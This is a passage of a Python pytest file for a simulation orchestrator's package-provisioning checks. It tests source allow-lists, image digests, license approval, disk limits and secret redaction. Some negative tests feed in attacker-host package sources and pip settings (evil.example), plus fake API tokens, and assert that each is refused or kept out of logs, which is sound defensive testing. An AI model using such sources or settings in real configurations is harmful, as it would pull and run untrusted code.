                "egl_headless": True, "sensor_probe_ok": True}

    def fetch_ok(item, dest):
        order.append("fetch")
        dest.parent.mkdir(parents=True, exist_ok=True)
        dest.write_bytes(asset_data)
        return len(asset_data)

    hooks = {"inspect_fn": inspect_ok,
             "pull_fn": lambda *a: order.append("pull"),
             "fetcher": fetch_ok,
             "install_fn": install_fn, "probe_fn": probe_fn,
             "free_bytes": 50 * GIB}
    svc = LS.LiveProductionService(cfg, contract=verified, owner="e2e-owner",
                                   provisioning_hooks=hooks)
    lease = store.acquire_execution_slot(tid, "e2e-owner", 60)
    st = svc._load_state(tid)
    receipt = svc._provisioning_preflight(
        tid, store.get_task(tid), st, "e2e-owner",
        int(lease["lease_generation"]))
    assert order == ["fetch", "inspect", "install", "probe"]  # download_plan 先执行
    assert receipt["download_plan"]["status"] == "applied"
    assert receipt["download_plan"]["fetched"] == 1
    assert receipt["image"]["status"] == "reused"
    assert receipt["install_probe"]["status"] == "installed_and_probed"
    assert receipt["cleanup"]["applied"] is True and not cleanup_dir.exists()
    assert receipt["disk_floor"]["min_free_bytes"] == 20 * GIB
    assert store.task_path(tid, "evidence",
                           "provisioning_receipt.json").is_file()
    # 信封内 approved 资产与运行时消费一致；信封外 URL 在任何下载/安装前拒绝
    env_rt = PR.envelope_from_authorized(envp, cfg)
    evil_calls: list[int] = []
    bad_recipe = dict(envp["install_probe"], assets=[
        dict(envp["install_probe"]["assets"][0],
             source="https://evil.example/pkg")])
    with pytest.raises(ProductError) as eiev:
        PR.run_install_and_probe(
            env_rt, bad_recipe,
            install_fn=lambda _i: evil_calls.append(1),
            probe_fn=probe_fn, free_bytes=50 * GIB)
    assert eiev.value.code == "PROVISIONING_SOURCE_DENIED"
    assert evil_calls == []
    # 负控 1：既有镜像摘要与批准值不符 → 阻塞且不调 pull/fetch/install
    cfg_bad = _cfg(tmp_path / "bad", provisioning={"allowed_sources": ["hf-mirror"]})
    cfg_bad.extra["platforms"]["mujoco"].update({
        "image": "fixture/p3:1", "image_digest": "sha256:" + "f" * 64})
    store_bad = TaskStore(cfg_bad.root)
    tid_bad, _ = RV._approved_task(store_bad, cfg_bad, "H1 摘要不符")
    verified_bad = CF.verify_task_contract(store_bad, cfg_bad, tid_bad)
    side: list[str] = []
    svc_bad = LS.LiveProductionService(
        cfg_bad, contract=verified_bad, owner="bad-owner",
        provisioning_hooks={
            "inspect_fn": lambda _i: {"present": True,
                                      "digest": "sha256:" + "d" * 64},
            "pull_fn": lambda *a: side.append("pull"),
            "fetcher": lambda *a: side.append("fetch"),
            "install_fn": lambda _i: side.append("install"),
            "probe_fn": lambda _i: side.append("probe")})
    lease_bad = store_bad.acquire_execution_slot(tid_bad, "bad-owner", 60)
    st_bad = svc_bad._load_state(tid_bad)
    with pytest.raises(ProductError) as eid:
        svc_bad._provisioning_preflight(
            tid_bad, store_bad.get_task(tid_bad), st_bad, "bad-owner",
            int(lease_bad["lease_generation"]))
    assert eid.value.code == "PROVISIONING_IMAGE_DIGEST_MISMATCH"
    assert side == []
    # 负控 2：缺件且信封有 approved image plan → 替身 pull 调一次
    cfg_pull = _cfg(tmp_path / "pull", provisioning={"allowed_sources": ["hf-mirror"]})
    cfg_pull.extra["platforms"]["mujoco"].update({
        "image": "fixture/p3:missing", "image_digest": "sha256:" + "e" * 64,
        "image_plan": {"name": "p3.tar", "url": "https://hf-mirror.com/p3.tar",
                       "bytes": 99, "license": "apache-2.0",
                       "sha256": "e" * 64, "dest_rel": "p3.tar"}})
    store_pull = TaskStore(cfg_pull.root)
    tid_pull, _ = RV._approved_task(store_pull, cfg_pull, "H1 缺件下载")
    vpull = CF.verify_task_contract(store_pull, cfg_pull, tid_pull)
    pulls: list[str] = []
    svc_pull = LS.LiveProductionService(
        cfg_pull, contract=vpull, owner="pull-owner",
        provisioning_hooks={
            "inspect_fn": lambda _i: None,
            "pull_fn": lambda image, item: (pulls.append(image) or
                                            {"digest": "sha256:" + "e" * 64}),
            "free_bytes": 50 * GIB})
    lease_p = store_pull.acquire_execution_slot(tid_pull, "pull-owner", 60)
    r_pull = svc_pull._provisioning_preflight(
        tid_pull, store_pull.get_task(tid_pull),
        svc_pull._load_state(tid_pull), "pull-owner",
        int(lease_p["lease_generation"]))
    assert pulls == ["fixture/p3:missing"]
    assert r_pull["image"]["status"] == "downloaded"
    assert r_pull["image"]["receipt"]["status"] == "downloaded"
    # 负控 3：缺件且信封无 plan → 阻塞
    cfg_miss = _cfg(tmp_path / "miss", provisioning={"allowed_sources": ["hf-mirror"]})
    cfg_miss.extra["platforms"]["mujoco"].update({"image": "fixture/p3:none"})
    store_m = TaskStore(cfg_miss.root)
    tid_m, _ = RV._approved_task(store_m, cfg_miss, "H1 缺件无计划")
    vmiss = CF.verify_task_contract(store_m, cfg_miss, tid_m)
    svc_m = LS.LiveProductionService(
        cfg_miss, contract=vmiss, owner="m-owner",
        provisioning_hooks={"inspect_fn": lambda _i: None})
    lease_m = store_m.acquire_execution_slot(tid_m, "m-owner", 60)
    with pytest.raises(ProductError) as eim:
        svc_m._provisioning_preflight(
            tid_m, store_m.get_task(tid_m), svc_m._load_state(tid_m),
            "m-owner", int(lease_m["lease_generation"]))
    assert eim.value.code == "PROVISIONING_IMAGE_MISSING"
    # 负控 4：contract 被改或 cfg 漂移 → CONTRACT_CHANGED，且在任何获取前拒绝
    drifted_cfg = _cfg(tmp_path / "drift",
                       provisioning={"allowed_sources": ["hf-mirror"]})
    drifted_cfg.extra["platforms"]["mujoco"].update({
        "image": "fixture/p3:1", "image_digest": "sha256:" + "d" * 64})
    store_d = TaskStore(drifted_cfg.root)
    tid_d, _ = RV._approved_task(store_d, drifted_cfg, "H1 漂移")
    vd = CF.verify_task_contract(store_d, drifted_cfg, tid_d)
    side2: list[str] = []
    svc_d = LS.LiveProductionService(
        drifted_cfg, contract=vd, owner="d-owner",
        provisioning_hooks={"inspect_fn": lambda _i: side2.append("inspect")})
    lease_d = store_d.acquire_execution_slot(tid_d, "d-owner", 60)
    # cfg 漂移：修改 cfg.provisioning allowed_sources
    drifted_cfg.provisioning = {"allowed_sources": ["hf-mirror",
                                                     "https://github.com/x"]}
    with pytest.raises(ProductError) as eic:
        svc_d._provisioning_preflight(
            tid_d, store_d.get_task(tid_d), svc_d._load_state(tid_d),
            "d-owner", int(lease_d["lease_generation"]))
    assert eic.value.code == "CONTRACT_CHANGED" and side2 == []
    # contract 被改（信封字段）→ CONTRACT_CHANGED 且无获取动作
    cfg_t = _cfg(tmp_path / "tamper", provisioning={"allowed_sources": ["hf-mirror"]})
    cfg_t.extra["platforms"]["mujoco"].update({
        "image": "fixture/p3:1", "image_digest": "sha256:" + "d" * 64})
    store_t = TaskStore(cfg_t.root)
    tid_t, _ = RV._approved_task(store_t, cfg_t, "H1 篡改")
    vt = CF.verify_task_contract(store_t, cfg_t, tid_t)
    tampered = json.loads(json.dumps(vt))
    tampered["environment"]["provisioning_envelope"]["allowed_sources"].append(
        {"host": "evil.example", "path_prefix": ""})
    side3: list[str] = []
    svc_t = LS.LiveProductionService(
        cfg_t, contract=tampered, owner="t-owner",
        provisioning_hooks={"inspect_fn": lambda _i: side3.append("inspect"),
                            "pull_fn": lambda *a: side3.append("pull"),
                            "fetcher": lambda *a: side3.append("fetch")})
    lease_t = store_t.acquire_execution_slot(tid_t, "t-owner", 60)
    with pytest.raises(ProductError) as eit:
        svc_t._provisioning_preflight(
            tid_t, store_t.get_task(tid_t), svc_t._load_state(tid_t),
            "t-owner", int(lease_t["lease_generation"]))
    assert eit.value.code == "CONTRACT_CHANGED" and side3 == []
    # 探针失败在任何 design session 前阻塞（preflight 直接抛）
    cfg_probe = _cfg(tmp_path / "probe",
                     provisioning={"allowed_sources": ["hf-mirror"]})
    cfg_probe.extra["platforms"]["mujoco"].update({
        "image": "fixture/p3:1", "image_digest": "sha256:" + "d" * 64,
        "install_probe": {"assets": [
            {"name": "pkg", "source": "https://hf-mirror.com/pkg",
             "version": "1", "sha256": "3" * 64, "license": "mit",
             "bytes": 64}],
            "minimal_step": {"steps": 2, "sensor": True,
                             "headless_egl": True}}})
    store_pr = TaskStore(cfg_probe.root)
    tid_pr, _ = RV._approved_task(store_pr, cfg_probe, "H1 探针失败")
    vpr = CF.verify_task_contract(store_pr, cfg_probe, tid_pr)
    svc_pr = LS.LiveProductionService(
        cfg_probe, contract=vpr, owner="pr-owner",
        provisioning_hooks={
            "inspect_fn": lambda _i: {"present": True,
                                      "digest": "sha256:" + "d" * 64},
            "install_fn": lambda _i: {"installed": True},
            "probe_fn": lambda _i: {"import_ok": True}})
    lease_pr = store_pr.acquire_execution_slot(tid_pr, "pr-owner", 60)
    with pytest.raises(ProductError) as eipr:
        svc_pr._provisioning_preflight(
            tid_pr, store_pr.get_task(tid_pr),
            svc_pr._load_state(tid_pr), "pr-owner",
            int(lease_pr["lease_generation"]))
    assert eipr.value.code == "PROVISIONING_PROBE_FAILED"


def test_h2_production_worker_adapter_runs_preflight_before_design(
        tmp_path, monkeypatch):
    from orchestrator.product.production import ProductionWorker
    cfg = _cfg(tmp_path / "worker", provisioning={"allowed_sources": ["hf-mirror"]})
    cfg.extra["platforms"]["mujoco"].update({
        "image": "fixture/p3:1", "image_digest": "sha256:" + "d" * 64,
        "install_probe": {
            "assets": [{"name": "pkg", "source": "https://hf-mirror.com/pkg",
                        "version": "1", "sha256": "4" * 64,
                        "license": "mit", "bytes": 64}],
            "imports": ["mujoco"],
            "minimal_step": {"steps": 2, "sensor": True,
                             "headless_egl": True}}})
    cdir = cfg.root / "cache" / "job-worker"
    cdir.mkdir(parents=True)
    (cdir / "t.tmp").write_bytes(b"x")
    cfg.extra["platforms"]["mujoco"]["cleanup_paths"] = [str(cdir)]
    store = TaskStore(cfg.root)
    tid, _ = RV._approved_task(store, cfg, "H2 worker 预置链")
    order: list[str] = []

    hooks = {
        "inspect_fn": lambda _img: (order.append("inspect") or
                                    {"present": True,
                                     "digest": "sha256:" + "d" * 64}),
        "fetcher": lambda *a: order.append("fetch"),
        "pull_fn": lambda *a: order.append("pull"),
        "install_fn": lambda _i: (order.append("install") or {"ok": True}),
        "probe_fn": lambda _i: (order.append("probe") or {
            "import_ok": True, "minimal_step_ok": True, "steps_run": 2,
            "egl_headless": True, "sensor_probe_ok": True}),
        "free_bytes": 50 * GIB,
    }
    monkeypatch.setattr(LS.LiveProductionService, "_kb_lookup",
                        lambda self, tid_, task_, *, query, phase: {
                            "query": query, "phase": phase, "status": {},
                            "hits": [], "log": ""})
    monkeypatch.setattr(LS.LiveProductionService, "_stage_kb_assets",
                        lambda self, tid_, hits, d: [])
    monkeypatch.setattr(LS.LiveProductionService, "_run_session",
                        lambda self, tid_, st_, *, phase, **kw: (
                            order.append("session:" + str(phase)) or {
                                "ok": False, "error": "stopped", "rc": 1,
                                "timed_out": False, "elapsed_s": 0.1,
                                "watchdog": {}, "proxy_stats": {},
                                "cleanup": {}, "transcript": ""}))
    monkeypatch.setattr(LS.LiveProductionService, "notify_result",
                        lambda self, task_id, **kw: {"status": "skipped"})
    worker = ProductionWorker(cfg, store=store, owner="prod-adapter",
                              provisioning_hooks=hooks)
    tick = worker.run_prod_tick()
    assert tick["started"] == 1
    assert order == ["inspect", "install", "probe", "session:design"], order
    assert not cdir.exists()
    evp = store.task_path(tid, "evidence", "provisioning_receipt.json")
    assert evp.is_file()
    rec = json.loads(evp.read_text())
    assert rec["install_probe"]["status"] == "installed_and_probed"
    assert rec["cleanup"]["applied"] is True
    res = store.read_result(tid)
    assert res["error_code"] == "DESIGN_SESSION_FAILED"
    # 无适配器（且缺件有 plan）→ 明确 PROVISIONING_ADAPTER_MISSING，不静默跳过
    cfg2 = _cfg(tmp_path / "noadapt",
                provisioning={"allowed_sources": ["hf-mirror"]})
    cfg2.extra["platforms"]["mujoco"].update({
        "image": "fixture/p3:missing", "image_plan": {
            "name": "p.tar", "url": "https://hf-mirror.com/p.tar",
            "bytes": 10, "license": "apache-2.0", "sha256": "a" * 64,
            "dest_rel": "p.tar"}})
    store2 = TaskStore(cfg2.root)
    tid2, _ = RV._approved_task(store2, cfg2, "H2 无适配器")
    called: list[str] = []
    monkeypatch.setattr(LS.LiveProductionService, "_run_session",
                        lambda self, *a, **k: called.append("session"))
    worker2 = ProductionWorker(
        cfg2, store=store2, owner="prod-noadapt",
        provisioning_hooks={"inspect_fn": lambda _i: None})
    tick2 = worker2.run_prod_tick()
    assert tick2["started"] == 1
    res2 = store2.read_result(tid2)
    assert res2["error_code"] == "PROVISIONING_ADAPTER_MISSING", res2
    assert "session" not in called
    # 磁盘低于 min_free_bytes → 停止新获取并阻塞，无 inspect/install
    cfg3 = _cfg(tmp_path / "disk",
                provisioning={"allowed_sources": ["hf-mirror"]})
    cfg3.extra["platforms"]["mujoco"].update({
        "image": "fixture/p3:1", "image_digest": "sha256:" + "d" * 64})
    store3 = TaskStore(cfg3.root)
    tid3, _ = RV._approved_task(store3, cfg3, "H2 磁盘底线")
    side: list[str] = []
    svc3 = LS.LiveProductionService(
        cfg3, contract=CF.verify_task_contract(store3, cfg3, tid3),
        owner="disk-owner",
        provisioning_hooks={"free_bytes": 1,
                            "inspect_fn": lambda _i: side.append("inspect")})
    lease3 = store3.acquire_execution_slot(tid3, "disk-owner", 60)
    with pytest.raises(ProductError) as eid:
        svc3._provisioning_preflight(
            tid3, store3.get_task(tid3), svc3._load_state(tid3),
            "disk-owner", int(lease3["lease_generation"]))
    assert eid.value.code == "PROVISIONING_DISK_FLOOR" and side == []


def test_h2_a5_license_approval_carried_in_gate1_contract(tmp_path):
    sel_r = {"name": "open-stack-r",
             "source": "https://github.com/allowed-org/repo",
             "commit": "b" * 40, "version": "v9",
             "license": "llama-3-community", "reason": "最贴合题面"}
    for approved_flag, expect_ok in ((True, True), (False, False)):
        cfg = _cfg(tmp_path / f"lic-{approved_flag}",
                   provisioning={"allowed_sources": [
                       "hf-mirror", "https://github.com/allowed-org"]})
        cfg.extra["platforms"]["mujoco"].update({
            "image": "fixture/p3:1",
            "image_digest": "sha256:" + "d" * 64,
            "stack_probe": {"steps": 1, "sensor": False,
                            "headless_egl": False},
            "license_approvals": {"open-stack-r": {
                "approved": True, "approver_id": "human:owner",
                "approval_ref": "appr-r",
                "license": "llama-3-community"}} if approved_flag else {}})
        store = TaskStore(cfg.root)
        tid, _ = RV._approved_task(store, cfg, f"H2 许可批准-{approved_flag}")
        vc = CF.verify_task_contract(store, cfg, tid)
        appr = vc["environment"]["provisioning_envelope"]["license_approvals"]
        assert ("open-stack-r" in appr) is approved_flag
        calls = {"install": 0, "probe": 0}
        svc = LS.LiveProductionService(
            cfg, contract=vc, owner="lic-owner",
            provisioning_hooks={
                "inspect_fn": lambda _i: {"present": True,
                                          "digest": "sha256:" + "d" * 64},
                "install_fn": lambda _i: (calls.__setitem__(
                    "install", calls["install"] + 1) or {"ok": True}),
                "probe_fn": lambda _i: (calls.__setitem__(
                    "probe", calls["probe"] + 1) or {
                        "import_ok": True, "minimal_step_ok": True,
                        "steps_run": 1, "egl_headless": True,
                        "sensor_probe_ok": True})})
        lease = store.acquire_execution_slot(tid, "lic-owner", 60)
        st = svc._load_state(tid)
        dout = tmp_path / f"dout-{approved_flag}"
        dout.mkdir()
        (dout / "stack_selection.json").write_text(json.dumps(sel_r),
                                                    encoding="utf-8")
        if expect_ok:
            rec = svc._validate_design_stack_selection(
                tid, dout, st, "lic-owner", int(lease["lease_generation"]))
            assert rec["license_approved_by_user"] is True
            assert calls == {"install": 1, "probe": 1}
            assert st["stack_install_receipt"]["status"] == \
                "stack_installed_and_probed"
        else:
            with pytest.raises(ProductError) as eil:
                svc._validate_design_stack_selection(
                    tid, dout, st, "lic-owner",
                    int(lease["lease_generation"]))
            assert eil.value.code == "PROVISIONING_LICENSE_RESTRICTED"
            assert calls == {"install": 0, "probe": 0}
            assert not store.task_path(
                tid, "evidence", "stack_install_receipt.json").is_file()
        store.release_execution(tid, "lic-owner",
                                int(lease["lease_generation"]), requeue=False)


def test_h2_h3_default_hooks_assets_selection_env_mirrors_secrets(
        tmp_path, monkeypatch):
    from types import SimpleNamespace
    # 宿主假造凭据：子进程 env/argv/输出/审计均不得出现
    fake_sk = "sk-" + "SECRETLEAK1234567890"
    fake_ghp = "ghp" + "_" + "SECRETLEAK1234567890"
    fake_aws = "AKIA" + "SECRETLEAK9999"
    monkeypatch.setenv("ANTHROPIC_API_KEY", fake_sk)
    monkeypatch.setenv("GITHUB_TOKEN", fake_ghp)
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", fake_aws)
    monkeypatch.setenv("ANTHROPIC_BASE_URL", "https://secret-host.example")
    env = PR.ProvisioningEnvelope(
        tmp_path / "root",
        allowed_sources=["hf-mirror", "https://github.com/allowed-org"])
    hooks = PR.default_provisioning_hooks()
    payload = b"DEFAULT-HOOKS-ASSET"
    sha = hashlib.sha256(payload).hexdigest()
    fetched: list[str] = []
    sub_calls: list[dict] = []

    def fake_fetch(item, dest):
        fetched.append(item["name"])
        dest.parent.mkdir(parents=True, exist_ok=True)
        dest.write_bytes(payload)
        return len(payload)

    monkeypatch.setattr(PR, "_default_fetch", fake_fetch)

    def fake_run(argv, **kw):
        sub_calls.append({"argv": list(argv), "env": dict(kw.get("env") or {})})
        if "--probe" in " ".join(argv):
            return SimpleNamespace(
                returncode=0,
                stdout='{"import_ok": true, "minimal_step_ok": true, '
                       '"steps_run": 2, "egl_headless": true, '
                       '"sensor_probe_ok": true, "leak": "' + fake_sk + '"}\n',
                stderr="")
        return SimpleNamespace(returncode=0,
                               stdout="installed " + fake_sk + "\n",
                               stderr="")

    monkeypatch.setattr(PR.subprocess, "run", fake_run)
    recipe = {
        "assets": [{"name": "pkg", "source": "https://hf-mirror.com/pkg.tar.gz",
                    "url": "https://hf-mirror.com/pkg.tar.gz",
                    "version": "1.2.3", "sha256": sha, "license": "mit",
                    "bytes": len(payload), "dest_rel": "pkg.tar.gz"}],
        "mirrors": ["https://pypi.tuna.tsinghua.edu.cn/simple"],
        "install_commands": ["pip install --index-url https://pypi.tuna.tsinghua.edu.cn/simple example"],
        "probe_commands": ["python probe.py --probe"],
        "minimal_step": {"steps": 2, "sensor": True, "headless_egl": True},
    }
    out = PR.run_install_and_probe(
        env, recipe, install_fn=hooks["install_fn"], probe_fn=hooks["probe_fn"],
        fetcher=fake_fetch, free_bytes=50 * GIB)
    assert out["status"] == "installed_and_probed"
    assert fetched == ["pkg"]
    assert out["assets"][0]["sha256"] == sha
    assert out["assets"][0]["version"] == "1.2.3"
    assert out["assets"][0]["license"] == "mit"
    # 子进程：非 login shell + 最小显式 env，凭据/代理均不出现
    assert len(sub_calls) == 2
    for call in sub_calls:
        argv = call["argv"]
        assert argv[0].split("/")[-1] in ("pip", "pip3", "python", "python3",
                                          "apt", "apt-get", "echo")
        assert "bash" not in argv and "-l" not in argv and "-c" not in argv
        e = call["env"]
        assert "ANTHROPIC_API_KEY" not in e and "GITHUB_TOKEN" not in e
        assert "AWS_SECRET_ACCESS_KEY" not in e
        assert "ANTHROPIC_BASE_URL" not in e
        assert "http_proxy" not in e and e["SIMPRAXIS_USE_PROXY"] == "0"
        assert "PIP_INDEX_URL" not in e or e["PIP_INDEX_URL"] == \
            "https://pypi.tuna.tsinghua.edu.cn/simple"
    e_inst = sub_calls[0]["env"]
    assert e_inst["PIP_INDEX_URL"] == \
        "https://pypi.tuna.tsinghua.edu.cn/simple"
    assert e_inst["PROVISIONING_ASSET_PKG"].endswith("pkg.tar.gz")
    # 输出/审计/回执不得含假造 secret（含 probe JSON 中的 leak 字段）
    blob = json.dumps(out, ensure_ascii=False)
    assert "SECRETLEAK" not in blob
    audit_txt = env.audit_log.read_text(encoding="utf-8")
    assert "SECRETLEAK" not in audit_txt
    assert "ANTHROPIC_API_KEY" not in audit_txt
    # 没有 install_commands：仅校验并获取资产也可成功
    recipe_no_cmd = {"assets": recipe["assets"],
                     "probe_commands": ["python probe.py --probe"],
                     "minimal_step": {"steps": 2, "sensor": True}}
    fetched.clear()
    out2 = PR.run_install_and_probe(
        env, recipe_no_cmd, install_fn=hooks["install_fn"],
        probe_fn=hooks["probe_fn"], fetcher=fake_fetch, free_bytes=50 * GIB)
    assert out2["status"] == "installed_and_probed"
    assert fetched == []  # 已有且摘要匹配 → 复用不重复 fetch
    assert out2["install"]["assets"][0]["verified"] is True
    # 未授权镜像源命令在任何命令执行前拒绝
    before = len(sub_calls)
    bad_recipe = dict(recipe, install_commands=[
        "pip install -i https://mirrors.aliyun.com/simple example"])
    with pytest.raises(ProductError) as eim:
        PR.run_install_and_probe(
            env, bad_recipe, install_fn=hooks["install_fn"],
            probe_fn=hooks["probe_fn"], fetcher=fake_fetch,
            free_bytes=50 * GIB)
    assert eim.value.code == "PROVISIONING_MIRROR_DENIED"
    assert len(sub_calls) == before
    # probe JSON 非法 → PROVISIONING_PROBE_FAILED
    def bad_json(argv, **kw):
        return SimpleNamespace(returncode=0, stdout="not-json\n", stderr="")

    monkeypatch.setattr(PR.subprocess, "run", bad_json)
    with pytest.raises(ProductError) as eip:
        PR.run_install_and_probe(
            env, recipe_no_cmd, install_fn=hooks["install_fn"],
            probe_fn=hooks["probe_fn"], fetcher=fake_fetch,
            free_bytes=50 * GIB)
    assert eip.value.code == "PROVISIONING_PROBE_FAILED"
    # 默认适配器消费 selection：校验并 fetch 制品，把 selection 经受限 env 传入命令
    monkeypatch.setattr(PR.subprocess, "run", fake_run)
    env_sel = PR.ProvisioningEnvelope(
        tmp_path / "root_sel",
        allowed_sources=["https://github.com/allowed-org"])
    sel = {"name": "stk", "source": "https://github.com/allowed-org/repo",
           "commit": "c" * 40, "version": "v1", "license": "mit",
           "reason": "最贴合",
           "artifact_url":
               "https://github.com/allowed-org/repo/archive.tar.gz",
           "bytes": len(payload), "sha256": sha, "dest_rel": "stk.tar.gz"}
    rec = PR.validate_stack_selection(env_sel, sel)
    assert rec["artifact_url"].endswith("archive.tar.gz")
    sub_calls.clear()
    fetched.clear()
    r_sel = PR.install_selected_stack(
        env_sel, rec, install_fn=hooks["install_fn"], probe_fn=hooks["probe_fn"],
        requirements={"steps": 2, "sensor": True, "headless_egl": True,
                      "install_commands": ["echo selection"],
                      "probe_commands": ["python probe.py --probe"]},
        fetcher=fake_fetch, free_bytes=50 * GIB)
    assert r_sel["status"] == "stack_installed_and_probed"
    assert fetched == ["stk"]
    inst_env = sub_calls[0]["env"]
    assert inst_env["PROVISIONING_SELECTION_COMMIT"] == "c" * 40
    assert inst_env["PROVISIONING_SELECTION_SOURCE"] == \
        "https://github.com/allowed-org/repo"
    assert inst_env["PROVISIONING_SELECTION_VERSION"] == "v1"
    assert inst_env["PROVISIONING_SELECTION_LICENSE"] == "mit"
    assert inst_env["PROVISIONING_SELECTION_ASSET"].endswith("stk.tar.gz")
    # 不支持任意 selection（无可校验制品字段）→ 默认适配器 fail-closed
    sel_nofile = dict(sel)
    sel_nofile.pop("artifact_url")
    rec2 = PR.validate_stack_selection(env_sel, sel_nofile)
    with pytest.raises(ProductError) as eiu:
        PR.install_selected_stack(
            env_sel, rec2, install_fn=hooks["install_fn"],
            probe_fn=hooks["probe_fn"], requirements={"steps": 2},
            fetcher=fake_fetch, free_bytes=50 * GIB)
    assert eiu.value.code == "PROVISIONING_SELECTION_UNVERIFIABLE"


def test_phase3_review_budget_stack_probe_env_apt_mirror_and_bare_hosts(
        tmp_path, monkeypatch):
    from types import SimpleNamespace
    payload = b"Z" * 60 if False else b"Z" * 60
    payload = b"Z" * 60
    sha = hashlib.sha256(payload).hexdigest()
    # 1) run_install_and_probe 超单批 cap / 低于磁盘底线 → 不调 fetcher/install/probe
    env_cap = PR.ProvisioningEnvelope(tmp_path / "cap",
                                      allowed_sources=["hf-mirror"],
                                      max_batch_download_bytes=50)
    recipe_60 = {"assets": [{
        "name": "a", "source": "https://hf-mirror.com/a",
        "url": "https://hf-mirror.com/a", "version": "1", "sha256": sha,
        "license": "mit", "bytes": 60}],
        "minimal_step": {"steps": 1}}
    side: list[str] = []
    with pytest.raises(ProductError) as eic:
        PR.run_install_and_probe(
            env_cap, recipe_60,
            install_fn=lambda _i: side.append("install"),
            probe_fn=lambda _i: side.append("probe"),
            fetcher=lambda *a: side.append("fetch"), free_bytes=50 * GIB)
    assert eic.value.code == "PROVISIONING_BATCH_CAP_EXCEEDED" and side == []
    env_floor = PR.ProvisioningEnvelope(tmp_path / "floor",
                                        allowed_sources=["hf-mirror"],
                                        max_batch_download_bytes=1000)
    with pytest.raises(ProductError) as eif:
        PR.run_install_and_probe(
            env_floor, recipe_60,
            install_fn=lambda _i: side.append("install"),
            probe_fn=lambda _i: side.append("probe"),
            fetcher=lambda *a: side.append("fetch"),
            free_bytes=env_floor.min_free_bytes + 10)
    assert eif.value.code == "PROVISIONING_DISK_FLOOR" and side == []
    # 2) contract build 超单批 cap → 阻塞
    cfg_cap = _cfg(tmp_path / "ccap",
                   provisioning={"allowed_sources": ["hf-mirror"],
                                 "max_batch_download_bytes": 50},
                   assets=[{"name": "a", "url": "https://hf-mirror.com/a",
                            "bytes": 60, "license": "mit", "sha256": sha,
                            "version": "1"}])
    bad_c = CF.build_contract(_task(cfg_cap), cfg_cap)
    assert bad_c["status"] == "needs_clarification"
    assert any("PROVISIONING_BATCH_CAP_EXCEEDED" in x
               for x in bad_c["clarifications"])
    # 3) install_selected_stack 超 cap → 在 install/probe/fetch 前拒绝
    env_sel_cap = PR.ProvisioningEnvelope(
        tmp_path / "selcap",
        allowed_sources=["https://github.com/allowed-org"],
        max_batch_download_bytes=50)
    sel = {"name": "s", "source": "https://github.com/allowed-org/repo",
           "commit": "d" * 40, "version": "v1", "license": "mit",
           "reason": "最贴合",
           "artifact_url": "https://github.com/allowed-org/repo/a.tgz",
           "bytes": 60, "sha256": sha, "dest_rel": "s.tgz"}
    rec = PR.validate_stack_selection(env_sel_cap, sel)
    with pytest.raises(ProductError) as eis:
        PR.install_selected_stack(
            env_sel_cap, rec,
            install_fn=lambda _i: side.append("install"),
            probe_fn=lambda _i: side.append("probe"),
            fetcher=lambda *a: side.append("fetch"), free_bytes=50 * GIB)
    assert eis.value.code == "PROVISIONING_BATCH_CAP_EXCEEDED" and side == []
    # 4) 默认 hooks：recipe env 在 probe 可见；stack_probe.assets 被 fetch+校验；
    #    pip/apt 配置只指向清华；recipe env 的 PIP_FIND_LINKS 被拒；裸 host 拒绝
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-" + "SECRETLEAK1234567890")
    env_d = PR.ProvisioningEnvelope(
        tmp_path / "dflt",
        allowed_sources=["hf-mirror", "https://github.com/allowed-org"])
    hooks = PR.default_provisioning_hooks()
    fetched: list[str] = []
    sub_calls: list[dict] = []

    def fake_fetch(item, dest):
        fetched.append(item["name"])
        dest.parent.mkdir(parents=True, exist_ok=True)
        dest.write_bytes(payload)
        return len(payload)

    def fake_run(argv, **kw):
        sub_calls.append({"argv": list(argv), "env": dict(kw.get("env") or {})})
        if "--probe" in " ".join(argv):
            return SimpleNamespace(
                returncode=0,
                stdout='{"import_ok": true, "minimal_step_ok": true, '
                       '"steps_run": 2, "egl_headless": true, '
                       '"sensor_probe_ok": true}\n', stderr="")
        return SimpleNamespace(returncode=0, stdout="ok\n", stderr="")

    monkeypatch.setattr(PR, "_default_fetch", fake_fetch)
    monkeypatch.setattr(PR.subprocess, "run", fake_run)
    recipe = {
        "assets": [{"name": "pkg", "source": "https://hf-mirror.com/pkg",
                    "url": "https://hf-mirror.com/pkg", "version": "1",
                    "sha256": sha, "license": "mit", "bytes": len(payload),
                    "dest_rel": "pkg.bin"}],
        "env": {"PYTHONPATH": "/opt/custom-python"},
        "install_commands": ["pip install --index-url https://pypi.tuna.tsinghua.edu.cn/simple x"],
        "probe_commands": ["python probe.py --probe"],
        "minimal_step": {"steps": 2, "sensor": True, "headless_egl": True},
    }
    out = PR.run_install_and_probe(
        env_d, recipe, install_fn=hooks["install_fn"],
        probe_fn=hooks["probe_fn"], fetcher=fake_fetch, free_bytes=50 * GIB)
    assert out["status"] == "installed_and_probed"
    assert fetched == ["pkg"]
    assert len(sub_calls) == 2
    e_inst, e_probe = sub_calls[0]["env"], sub_calls[1]["env"]
    # 默认探针与安装共享同一 sanitized recipe env 与资产路径
    assert e_probe["PYTHONPATH"] == "/opt/custom-python"
    assert e_probe["PROVISIONING_ASSET_PKG"].endswith("pkg.bin")
    assert e_inst["PROVISIONING_ASSET_PKG"].endswith("pkg.bin")
    # pip/apt 受控配置文件只指向授权清华镜像
    pip_conf = Path(e_inst["PIP_CONFIG_FILE"])
    apt_conf = Path(e_inst["APT_CONFIG"])
    assert pip_conf.is_file() and any(
        h in pip_conf.read_text(encoding="utf-8")
        for h in PR.PACKAGE_MIRROR_HOSTS)
    assert apt_conf.is_file()
    sources = (apt_conf.parent / "apt.sources.list").read_text(encoding="utf-8")
    assert "pypi.tuna.tsinghua.edu.cn" in sources or \
        "mirrors.tuna.tsinghua.edu.cn" in sources or \
        "mirrors.ustc.edu.cn" in sources
    assert "PIP_FIND_LINKS" not in e_inst and "PIP_TRUSTED_HOST" not in e_inst
    # recipe env 注入 PIP_FIND_LINKS/PIP_CONFIG_FILE → 执行前拒绝
    for bad_env in ({"PIP_FIND_LINKS": "https://evil.example/simple"},
                    {"PIP_CONFIG_FILE": "/tmp/evil.conf"}):
        before = len(sub_calls)
        with pytest.raises(ProductError) as eienv:
            PR.run_install_and_probe(
                env_d, dict(recipe, env=bad_env),
                install_fn=hooks["install_fn"], probe_fn=hooks["probe_fn"],
                fetcher=fake_fetch, free_bytes=50 * GIB)
        assert eienv.value.code == "PROVISIONING_ENV_FORBIDDEN"
        assert len(sub_calls) == before
